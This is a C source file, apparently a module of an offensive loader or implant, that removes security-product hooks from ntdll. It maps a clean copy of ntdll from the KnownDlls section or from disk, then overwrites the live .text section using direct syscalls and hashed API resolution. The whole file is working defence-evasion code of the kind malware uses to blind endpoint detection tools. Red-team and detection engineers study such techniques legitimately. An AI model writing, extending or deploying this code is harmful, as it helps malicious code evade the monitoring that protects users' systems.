#include "Windows.h"
#include "arsenal/unhooking.h"
#include "hook_context.h"
#include "config.h"
#include "lib/cstdlib.h"
#include "lib/hashing.h"
#include "lib/hooks.h"
#include "lib/log.h"
#include "lib/syscalls.h"
#include "lib/winapi.h"

/* Named constants for the UNHOOKING enum projected from build configuration. */
#define UNHOOKING_KNOWN_DLLS 0
#define UNHOOKING_DISK 1
#define UNHOOKING_NONE 2

/* NT definitions normally provided by winternl.h, which this project avoids. */
#ifndef OBJ_CASE_INSENSITIVE
#define OBJ_CASE_INSENSITIVE 0x00000040L
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(status) (((NTSTATUS)(status)) >= 0)
#endif
#define VELES_FILE_OPEN 0x00000001
#define VELES_FILE_SYNCHRONOUS_IO_NONALERT 0x00000020
#define VELES_FILE_NON_DIRECTORY_FILE 0x00000040

#if UNHOOKING != UNHOOKING_NONE

typedef struct {
    union {
        NTSTATUS Status;
        PVOID Pointer;
    } Status;
    ULONG_PTR Information;
} VelesIoStatusBlock, *PVelesIoStatusBlock;

typedef NTSTATUS(NTAPI *NTOPENSECTION)(PHANDLE SectionHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes);
typedef NTSTATUS(NTAPI *NTCREATEFILE)(PHANDLE FileHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes, PVelesIoStatusBlock IoStatusBlock, PLARGE_INTEGER AllocationSize, ULONG FileAttributes, ULONG ShareAccess, ULONG CreateDisposition, ULONG CreateOptions, PVOID EaBuffer, ULONG EaLength);
typedef NTSTATUS(NTAPI *NTUNMAPVIEWOFSECTION)(HANDLE ProcessHandle, PVOID BaseAddress);
typedef NTSTATUS(NTAPI *NTFLUSHINSTRUCTIONCACHE)(HANDLE ProcessHandle, PVOID BaseAddress, ULONG NumberOfBytesToFlush);

/* Only required for builds without API hashing where the calls below compile
 * to plain imports resolved by the linker from ntdll.lib. */
extern NTSTATUS NTAPI NtOpenSection(PHANDLE SectionHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes);
extern NTSTATUS NTAPI NtCreateFile(PHANDLE FileHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes, PVelesIoStatusBlock IoStatusBlock, PLARGE_INTEGER AllocationSize, ULONG FileAttributes, ULONG ShareAccess, ULONG CreateDisposition, ULONG CreateOptions, PVOID EaBuffer, ULONG EaLength);
extern NTSTATUS NTAPI NtUnmapViewOfSection(HANDLE ProcessHandle, PVOID BaseAddress);
extern NTSTATUS NTAPI NtFlushInstructionCache(HANDLE ProcessHandle, PVOID BaseAddress, ULONG NumberOfBytesToFlush);

/* CALL_SYSCALL owns the return statement, so each routed routine gets a thin
 * wrapper that follows the same pattern as the generated hooks in lib/hooks.c. */
static NTSTATUS CallNtUnmapViewOfSection(HANDLE ProcessHandle, PVOID BaseAddress) { CALL_SYSCALL(NTUNMAPVIEWOFSECTION, NtUnmapViewOfSection, UNHOOKING_NTUNMAPVIEWOFSECTION_HASH, (ProcessHandle, BaseAddress)); }

static NTSTATUS CallNtFlushInstructionCache(HANDLE ProcessHandle, PVOID BaseAddress, ULONG NumberOfBytesToFlush) { CALL_SYSCALL(NTFLUSHINSTRUCTIONCACHE, NtFlushInstructionCache, UNHOOKING_NTFLUSHINSTRUCTIONCACHE_HASH, (ProcessHandle, BaseAddress, NumberOfBytesToFlush)); }

/* Protection changes around the copy must not execute through ntdll while its
 * .text section is non-executable. Always use the loader's direct syscall
 * trampoline for this critical window, regardless of the configured strategy. */
static NTSTATUS CallNtProtectVirtualMemoryDirect(HANDLE ProcessHandle, PVOID *BaseAddress, PSIZE_T RegionSize, ULONG NewProtection, PULONG OldProtection) { return DIRECT_HASH(NTPROTECTVIRTUALMEMORY_HASH, ProcessHandle, BaseAddress, RegionSize, NewProtection, OldProtection); }

#if UNHOOKING == UNHOOKING_KNOWN_DLLS
static NTSTATUS CallNtOpenSection(PHANDLE SectionHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes) { CALL_SYSCALL(NTOPENSECTION, NtOpenSection, UNHOOKING_NTOPENSECTION_HASH, (SectionHandle, DesiredAccess, ObjectAttributes)); }
#elif UNHOOKING == UNHOOKING_DISK

/* Converts the configured Win32 path into a heap-allocated NT path. */
static PWCHAR BuildNtPath(void) {
    PWCHAR path = CharToWchar(UNHOOKING_PATH);
    if (path == NULL) return NULL;

    SIZE_T length = (SIZE_T)StringLengthW(path);
    /* L"\??\" prefix plus converted path plus the NUL terminator. */
    PWCHAR ntPath = (PWCHAR)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(WCHAR) * (length + 5));
    if (ntPath != NULL) wstr_cat(ntPath, L"\\??\\", path);

    HeapFree(GetProcessHeap(), 0, path);
    return ntPath;
}

static NTSTATUS CallNtCreateFile(PHANDLE FileHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes, PVelesIoStatusBlock IoStatusBlock, PLARGE_INTEGER AllocationSize, ULONG FileAttributes, ULONG ShareAccess, ULONG CreateDisposition, ULONG CreateOptions, PVOID EaBuffer, ULONG EaLength) { CALL_SYSCALL(NTCREATEFILE, NtCreateFile, UNHOOKING_NTCREATEFILE_HASH, (FileHandle, DesiredAccess, ObjectAttributes, IoStatusBlock, AllocationSize, FileAttributes, ShareAccess, CreateDisposition, CreateOptions, EaBuffer, EaLength)); }
#endif

static BOOL SectionNameEquals(const IMAGE_SECTION_HEADER *section, const char *name) {
    SIZE_T nameLength = str_len(name);
    if (nameLength > IMAGE_SIZEOF_SHORT_NAME) return FALSE;

    SIZE_T i = 0;
    for (; i < nameLength; i++) {
        if (section->Name[i] != (BYTE)name[i]) return FALSE;
    }
    for (; i < IMAGE_SIZEOF_SHORT_NAME; i++) {
        if (section->Name[i] != 0) return FALSE;
    }
    return TRUE;
}

static BOOL GetImageHeaders(ULONG_PTR base, SIZE_T mappedSize, PIMAGE_NT_HEADERS *headers) {
    if (base == 0 || headers == NULL) return FALSE;
    if (mappedSize != 0 && mappedSize < sizeof(IMAGE_DOS_HEADER)) return FALSE;

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew < 0) return FALSE;
    if (mappedSize != 0 && ((SIZE_T)dos->e_lfanew > mappedSize || sizeof(IMAGE_NT_HEADERS) > mappedSize - (SIZE_T)dos->e_lfanew)) return FALSE;

    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->FileHeader.NumberOfSections == 0) return FALSE;
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 || nt->FileHeader.SizeOfOptionalHeader < sizeof(IMAGE_OPTIONAL_HEADER)) return FALSE;
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC || nt->OptionalHeader.SizeOfImage == 0) return FALSE;
    if (nt->OptionalHeader.SizeOfHeaders > nt->OptionalHeader.SizeOfImage) return FALSE;
    if (mappedSize != 0 && nt->OptionalHeader.SizeOfImage > mappedSize) return FALSE;

    SIZE_T sectionOffset = (SIZE_T)((PBYTE)IMAGE_FIRST_SECTION(nt) - (PBYTE)base);
    SIZE_T sectionBytes = (SIZE_T)nt->FileHeader.NumberOfSections * sizeof(IMAGE_SECTION_HEADER);
    if (sectionOffset > nt->OptionalHeader.SizeOfHeaders || sectionBytes > nt->OptionalHeader.SizeOfHeaders - sectionOffset) return FALSE;

    *headers = nt;
    return TRUE;
}

static PBYTE FindSectionByName(ULONG_PTR base, PIMAGE_NT_HEADERS nt, const char *name, DWORD *sectionRva, DWORD *sectionSize) {
    PIMAGE_SECTION_HEADER current = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, current++) {
        if (!SectionNameEquals(current, name)) continue;
        if (current->Misc.VirtualSize == 0 || current->VirtualAddress >= nt->OptionalHeader.SizeOfImage) return NULL;
        if (current->Misc.VirtualSize > nt->OptionalHeader.SizeOfImage - current->VirtualAddress) return NULL;
        *sectionRva = current->VirtualAddress;
        *sectionSize = current->Misc.VirtualSize;
        return (PBYTE)(base + current->VirtualAddress);
    }
    return NULL;
}

static Result ValidateTextRelocations(ULONG_PTR clean, PIMAGE_NT_HEADERS nt, DWORD textRva, DWORD textSize) {
    if (nt->OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_BASERELOC) return RESULT_OK;
    IMAGE_DATA_DIRECTORY directory = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (directory.VirtualAddress == 0 || directory.Size == 0) return RESULT_OK;
    if (directory.VirtualAddress >= nt->OptionalHeader.SizeOfImage || directory.Size > nt->OptionalHeader.SizeOfImage - directory.VirtualAddress) return RESULT_APP("ntdll has an invalid relocation directory");

    DWORD offset = 0;
    DWORD textEnd = textRva + textSize;
    while (offset < directory.Size) {
        if (directory.Size - offset < sizeof(IMAGE_BASE_RELOCATION)) return RESULT_APP("ntdll has a truncated relocation block");
        PIMAGE_BASE_RELOCATION block = (PIMAGE_BASE_RELOCATION)(clean + directory.VirtualAddress + offset);
        if (block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) || block->SizeOfBlock > directory.Size - offset) return RESULT_APP("ntdll has an invalid relocation block");
        if ((block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) % sizeof(WORD) != 0) return RESULT_APP("ntdll has a malformed relocation block");
        if (block->VirtualAddress >= nt->OptionalHeader.SizeOfImage) return RESULT_APP("ntdll relocation block is outside the image");

        DWORD entryCount = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        PWORD entries = (PWORD)(block + 1);
        for (DWORD i = 0; i < entryCount; i++) {
            WORD type = entries[i] >> 12;
            DWORD pageOffset = entries[i] & 0x0fff;
            if (pageOffset >= nt->OptionalHeader.SizeOfImage - block->VirtualAddress) return RESULT_APP("ntdll relocation target is outside the image");
            DWORD targetRva = block->VirtualAddress + pageOffset;
            if (targetRva < textRva || targetRva >= textEnd || type == IMAGE_REL_BASED_ABSOLUTE) continue;
            if (type != IMAGE_REL_BASED_DIR64 || textSize < sizeof(ULONGLONG) || targetRva > textEnd - sizeof(ULONGLONG)) return RESULT_APP("ntdll .text contains an unsupported relocation");
        }
        offset += block->SizeOfBlock;
    }
    return RESULT_OK;
}

static void ApplyTextRelocations(ULONG_PTR live, ULONG_PTR clean, PIMAGE_NT_HEADERS nt, DWORD textRva, DWORD textSize) {
    if (nt->OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_BASERELOC) return;
    IMAGE_DATA_DIRECTORY directory = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (directory.VirtualAddress == 0 || directory.Size == 0) return;

    LONGLONG delta = (LONGLONG)live - (LONGLONG)nt->OptionalHeader.ImageBase;
    DWORD offset = 0;
    DWORD textEnd = textRva + textSize;
    while (offset < directory.Size) {
        PIMAGE_BASE_RELOCATION block = (PIMAGE_BASE_RELOCATION)(clean + directory.VirtualAddress + offset);
        DWORD entryCount = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        PWORD entries = (PWORD)(block + 1);
        for (DWORD i = 0; i < entryCount; i++) {
            WORD type = entries[i] >> 12;
            DWORD targetRva = block->VirtualAddress + (entries[i] & 0x0fff);
            if (targetRva < textRva || targetRva >= textEnd) continue;
            if (type == IMAGE_REL_BASED_DIR64) *(ULONGLONG *)(live + targetRva) += (ULONGLONG)delta;
        }
        offset += block->SizeOfBlock;
    }
}

static Result OverwriteTextSection(ULONG_PTR live, ULONG_PTR clean, SIZE_T cleanViewSize) {
    PIMAGE_NT_HEADERS ntLive = NULL;
    PIMAGE_NT_HEADERS ntClean = NULL;
    if (!GetImageHeaders(live, 0, &ntLive) || !GetImageHeaders(clean, cleanViewSize, &ntClean)) return RESULT_APP("failed to validate the ntdll image headers");
    if (ntLive->FileHeader.TimeDateStamp != ntClean->FileHeader.TimeDateStamp || ntLive->OptionalHeader.SizeOfImage != ntClean->OptionalHeader.SizeOfImage) return RESULT_APP("the clean ntdll does not match the loaded ntdll build");

    DWORD liveRva = 0;
    DWORD cleanRva = 0;
    DWORD liveSize = 0;
    DWORD cleanSize = 0;
    PBYTE liveText = FindSectionByName(live, ntLive, ".text", &liveRva, &liveSize);
    PBYTE cleanText = FindSectionByName(clean, ntClean, ".text", &cleanRva, &cleanSize);
    if (liveText == NULL || cleanText == NULL) return RESULT_APP("failed to locate the ntdll .text section");
    if (liveRva != cleanRva || liveSize != cleanSize) return RESULT_APP("ntdll .text section layout mismatch");

    Result result = ValidateTextRelocations(clean, ntClean, cleanRva, cleanSize);
    if (RESULT_FAILED(result)) return result;

    DINFO("Restoring ntdll .text (%lu bytes)", liveSize);

    PVOID region = (PVOID)liveText;
    SIZE_T regionSize = liveSize;
    ULONG oldProtect = 0;
    NTSTATUS status = CallNtProtectVirtualMemoryDirect(xGetCurrentProcess(), &region, &regionSize, PAGE_READWRITE, &oldProtect);
    if (!NT_SUCCESS(status)) return RESULT_NTAPI(status, "NtProtectVirtualMemory");

    /* No API or system call may run while ntdll .text is non-executable. */
    mem_cpy(liveText, cleanText, liveSize);
    ApplyTextRelocations(live, clean, ntClean, cleanRva, cleanSize);

    region = (PVOID)liveText;
    regionSize = liveSize;
    ULONG ignored = 0;
    status = CallNtProtectVirtualMemoryDirect(xGetCurrentProcess(), &region, &regionSize, oldProtect, &ignored);
    if (!NT_SUCCESS(status)) return RESULT_NTAPI(status, "NtProtectVirtualMemory");

    NTSTATUS flushStatus = CallNtFlushInstructionCache(xGetCurrentProcess(), liveText, liveSize);
    if (!NT_SUCCESS(flushStatus)) return RESULT_NTAPI(flushStatus, "NtFlushInstructionCache");

    return RESULT_OK;
}

static void InitObjectAttributes(OBJECT_ATTRIBUTES *attributes, UNICODE_STRING *objectName, PWSTR name) {
    objectName->Length = (USHORT)(StringLengthW(name) * sizeof(WCHAR));
    objectName->MaximumLength = objectName->Length + sizeof(WCHAR);
    objectName->Buffer = name;

    attributes->Length = sizeof(OBJECT_ATTRIBUTES);
    attributes->RootDirectory = NULL;
    attributes->ObjectName = objectName;
    attributes->Attributes = OBJ_CASE_INSENSITIVE;
    attributes->SecurityDescriptor = NULL;
    attributes->SecurityQualityOfService = NULL;
}

#if UNHOOKING == UNHOOKING_KNOWN_DLLS
/* The object manager keeps a pristine image of every Known DLL in a section
 * object under \KnownDlls; mapping it yields unhooked ntdll bytes without
 * touching the file system. */
static Result MapCleanSection(HANDLE *section, HANDLE *file) {
    WCHAR name[] = L"\\KnownDlls\\ntdll.dll";
    UNICODE_STRING objectName;
    OBJECT_ATTRIBUTES attributes;
    InitObjectAttributes(&attributes, &objectName, name);

    *file = NULL;
    NTSTATUS status = CallNtOpenSection(section, SECTION_MAP_READ, &attributes);
    if (!NT_SUCCESS(status)) return RESULT_NTAPI(status, "NtOpenSection");
    return RESULT_OK;
}
#elif UNHOOKING == UNHOOKING_DISK
/* Maps the on-disk ntdll as an image section. The kernel applies the image
 * layout; relocation fixups for the live module base are applied before the
 * clean .text bytes become executable. */
static Result MapCleanSection(HANDLE *section, HANDLE *file) {
    PWCHAR ntPath = BuildNtPath();
    if (ntPath == NULL) return RESULT_APP("failed to allocate the ntdll disk path");

    UNICODE_STRING objectName;
    OBJECT_ATTRIBUTES attributes;
    InitObjectAttributes(&attributes, &objectName, ntPath);

    *file = NULL;
    *section = NULL;

    VelesIoStatusBlock ioStatus = {0};
    NTSTATUS status = CallNtCreateFile(file, FILE_READ_DATA | SYNCHRONIZE, &attributes, &ioStatus, NULL, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, VELES_FILE_OPEN, VELES_FILE_NON_DIRECTORY_FILE | VELES_FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
    HeapFree(GetProcessHeap(), 0, ntPath);
    if (!NT_SUCCESS(status)) return RESULT_NTAPI(status, "NtCreateFile");

    status = NtCreateSection(section, SECTION_MAP_READ, NULL, NULL, PAGE_READONLY, SEC_IMAGE, *file);
    if (!NT_SUCCESS(status)) {
        NtClose(*file);
        *file = NULL;
        return RESULT_NTAPI(status, "NtCreateSection");
    }
    return RESULT_OK;
}
#endif

Result UnhookNtdll(PInstance inst) {
    (void)inst;
    DINFO("Unhooking ntdll...");

    ULONG_PTR live = (ULONG_PTR)xGetModuleHandleByHash(NTDLL_HASH);
    if (live == 0) return RESULT_APP("failed to locate the loaded ntdll module");

    HANDLE section = NULL;
    HANDLE file = NULL;
    Result result = MapCleanSection(&section, &file);
    if (RESULT_FAILED(result)) return result;

    PVOID view = NULL;
    SIZE_T viewSize = 0;
    NTSTATUS status = NtMapViewOfSection(section, xGetCurrentProcess(), &view, 0, 0, NULL, &viewSize, ViewShare, 0, PAGE_READONLY);
    if (!NT_SUCCESS(status)) {
        result = RESULT_NTAPI(status, "NtMapViewOfSection");
    } else {
        result = OverwriteTextSection(live, (ULONG_PTR)view, viewSize);
    }

    if (view != NULL) {
        status = CallNtUnmapViewOfSection(xGetCurrentProcess(), view);
        if (!NT_SUCCESS(status)) DLOG_RESULT(RESULT_NTAPI(status, "NtUnmapViewOfSection"), "UnhookNtdll");
    }
    NtClose(section);
    if (file != NULL) NtClose(file);

    return result;
}

#else
Result UnhookNtdll(PInstance inst) {
    (void)inst;
    return RESULT_OK;
}
#endif

Result unhooking_initialize_hook(const HookContext *ctx) {
    Result result = UnhookNtdll(ctx->instance);
    if (RESULT_FAILED(result)) DLOG_RESULT(result, "UnhookNtdll");
    return RESULT_OK;
}
